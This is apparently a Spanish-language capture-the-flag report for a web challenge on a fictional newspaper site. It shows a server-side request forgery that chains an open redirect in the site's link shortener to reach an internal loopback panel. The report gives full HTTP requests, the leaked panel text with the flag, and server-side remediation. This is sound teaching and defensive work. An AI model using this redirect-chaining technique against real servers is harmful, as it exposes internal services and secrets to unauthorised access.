# Reto 82 · WEB · «La portada de Navidad: Periódico Mochuelo» (46 pts) — Reporte #392

- **Evento:** CTF Noche Bug-ena de VDP.DO · Grupo AREPATECH
- **Reto / cid:** 82 / 97 (WEB, 46 pts)
- **Reporte:** #392 · REPORTE ACEPTADO · EXCELENTE (100 %)
- **Enviado por:** Daniel (@nosedimetuxd) · 23 dic 2026, 21:22:25 GMT-5
- **Estado:** Resuelto por el grupo (puntos canjeados)

> **Veredicto de Meow-Meow:** Reporte aceptado: el hallazgo es correcto y los pasos permiten reproducirlo, con la dirección del panel, el rechazo del enlace directo, el enlace corto creado y la tarjeta con el sello, además de la causa y una remediación en el servidor. Para futuras entregas, eviten afirmar que se pueden sondear otros servicios internos si no lo demuestran con una captura o respuesta concreta; el lector de tarjetas solo alcanza el sitio y el panel. También conviene separar con claridad los remedios principales de los parciales.

---
# Falsificación de solicitudes del lado del servidor (SSRF) mediante redirección abierta en acortador de enlaces (`/cortos` → `/tarjetas`) — Periódico Mochuelo

**Flag / Sello de cierre:** `VDP{lote8_w23_maqa0nm8o1ekpq}`

## Resumen

La función de generación de tarjetas del Periódico Mochuelo (`POST /tarjetas`) recibe una URL en el parámetro `enlace` y realiza una petición HTTP desde el servidor para extraer el título y el texto de la página. Aunque `/tarjetas` valida inicialmente que la URL ingresada pertenezca al dominio del periódico (rechazando con `422` direcciones como `http://127.0.0.1:8099/cierre`), el cliente HTTP del servidor **sigue redirecciones automáticamente sin revalidar la URL o IP de destino**.

Al mismo tiempo, el acortador público `POST /cortos` permite crear enlaces cortos en el propio dominio del periódico (`https://<copia>.vpd.do/c/<id>`) que redirigen a cualquier URL arbitraria, incluida `http://127.0.0.1:8099/cierre` (revelada en `/erratas`). Pasando ese enlace corto a `POST /tarjetas`, se evade la validación de dominio, el servidor sigue la redirección hacia la interfaz de loopback (`127.0.0.1:8099/cierre`) y renderiza en la tarjeta el panel interno de cierre de la edición 1.208 con el sello de imprenta `VDP{lote8_w23_maqa0nm8o1ekpq}`.

---

## Pasos para reproducir

### 1. Identificar la ruta interna y contrastar el comportamiento de `/tarjetas`

1. En `GET /erratas`, la nota *Edición 1.207, página 6* revela la dirección interna del panel de cierre: `http://127.0.0.1:8099/cierre` (accesible únicamente desde el propio servidor).
2. **Comportamiento normal en `POST /tarjetas`:**
  - Al enviar `enlace=https://7bbd43d6e954.vpd.do/notas/puente`, el servidor responde `200 OK` y genera la tarjeta de la nota pública.
  - Al enviar directamente `enlace=http://127.0.0.1:8099/cierre`, el servidor bloquea la petición con **HTTP 422**: `Las tarjetas se hacen solo con enlaces del periódico, y ese no es del periódico.`

### 2. Crear un enlace corto apuntando al panel interno (`POST /cortos`)

1. Acceder a `GET /cortos` para obtener el token `_csrf`.
2. Enviar `POST /cortos` con `direccion=http://127.0.0.1:8099/cierre`:
  ```http
  POST /cortos HTTP/2
  Host: 7bbd43d6e954.vpd.do
  Content-Type: application/x-www-form-urlencoded
  
  _csrf=<token>&direccion=http%3A%2F%2F127.0.0.1%3A8099%2Fcierre
  ```

3. **Respuesta (`200 OK`):** el sitio genera el enlace corto `https://7bbd43d6e954.vpd.do/c/bke3ka` (*«Lleva a [http://127.0.0.1:8099/cierre»](http://127.0.0.1:8099/cierre%C2%BB)*).

### 3. Explotar la SSRF pasando el enlace corto a `POST /tarjetas`

1. Obtener el token `_csrf` de `GET /tarjetas`.
2. Enviar `POST /tarjetas` con `enlace=https://7bbd43d6e954.vpd.do/c/bke3ka`:
  ```http
  POST /tarjetas HTTP/2
  Host: 7bbd43d6e954.vpd.do
  Content-Type: application/x-www-form-urlencoded
  
  _csrf=<token>&enlace=https%3A%2F%2F7bbd43d6e954.vpd.do%2Fc%2Fbke3ka
  ```

3. **Respuesta observada (`200 OK`):** El servidor acepta el dominio `7bbd43d6e954.vpd.do`, sigue la redirección hacia `http://127.0.0.1:8099/cierre` y muestra el contenido completo del panel de cierre en la tarjeta:
  ```text
  Panel de cierre
  Edición 1.208, jueves 24 de diciembre. Páginas listas: 8 de 8.
  Portada: «La noche en que el río devolvió la campana».
  Sello de cierre: VDP{lote8_w23_maqa0nm8o1ekpq}
  La imprenta tira 3.000 ejemplares de lo que le llegue con este sello. No sale de la redacción.
  ```

---

## Impacto

- **Acceso no autorizado a servicios internos (`127.0.0.1:8099/cierre`):** cualquier usuario anónimo en Internet puede leer la portada inédita de Navidad y el sello de cierre privado de la imprenta.
- **Riesgo de impresión fraudulenta:** según el propio panel, la imprenta imprime 3.000 ejemplares de lo que llegue con ese sello, por lo que filtrar el sello compromete la integridad de la edición impresa.
- **Exposición de la red interna:** el mismo vector permite sondear otros endpoints o servicios en `localhost` o en la red interna del servidor desde `/tarjetas`.

---

## Remediación sugerida

### Corrección de la causa raíz (servidor)

1. **No realizar peticiones HTTP externas desde `/tarjetas` para leer notas propias:**
  - Extraer el identificador/slug de la ruta (`/notas/<slug>`) y consultar directamente el almacén de datos interno en lugar de hacer una petición HTTP saliente.

2. **Si el cliente HTTP es necesario, deshabilitar redirecciones y validar la IP resuelta en cada salto:**
  - Configurar `allow_redirects=False` (o un hook de redirección que vuelva a validar esquema `https`, dominio permitido e IP pública no reservada antes de conectar), bloqueando rangos privados y de loopback (`127.0.0.0/8`, `10.0.0.0/8`, `172.16.0.0/12`, `192.168.0.0/16`, `169.254.0.0/16`, `::1`).

3. **Restringir `/cortos` para impedir redirecciones a direcciones internas:**
  - Rechazar en `POST /cortos` direcciones con IP privada, `localhost` o esquemas distintos de `http`/`https` públicos.

### Controles adicionales de defensa en profundidad

1. **Autenticación en el panel de cierre (`127.0.0.1:8099/cierre`):** no confiar únicamente en el aislamiento de red (*loopback*); exigir sesión autenticada y autorización explícita para la redacción.
2. **Rotar el sello de cierre** de la edición 1.208 tras corregir la vulnerabilidad.

---

## Referencias

- **CWE-918:** *Server-Side Request Forgery (SSRF)*
- **CWE-601:** *URL Redirection to Untrusted Site ('Open Redirect')*
- **OWASP Top 10 (A10:2021):** *Server-Side Request Forgery (SSRF)*
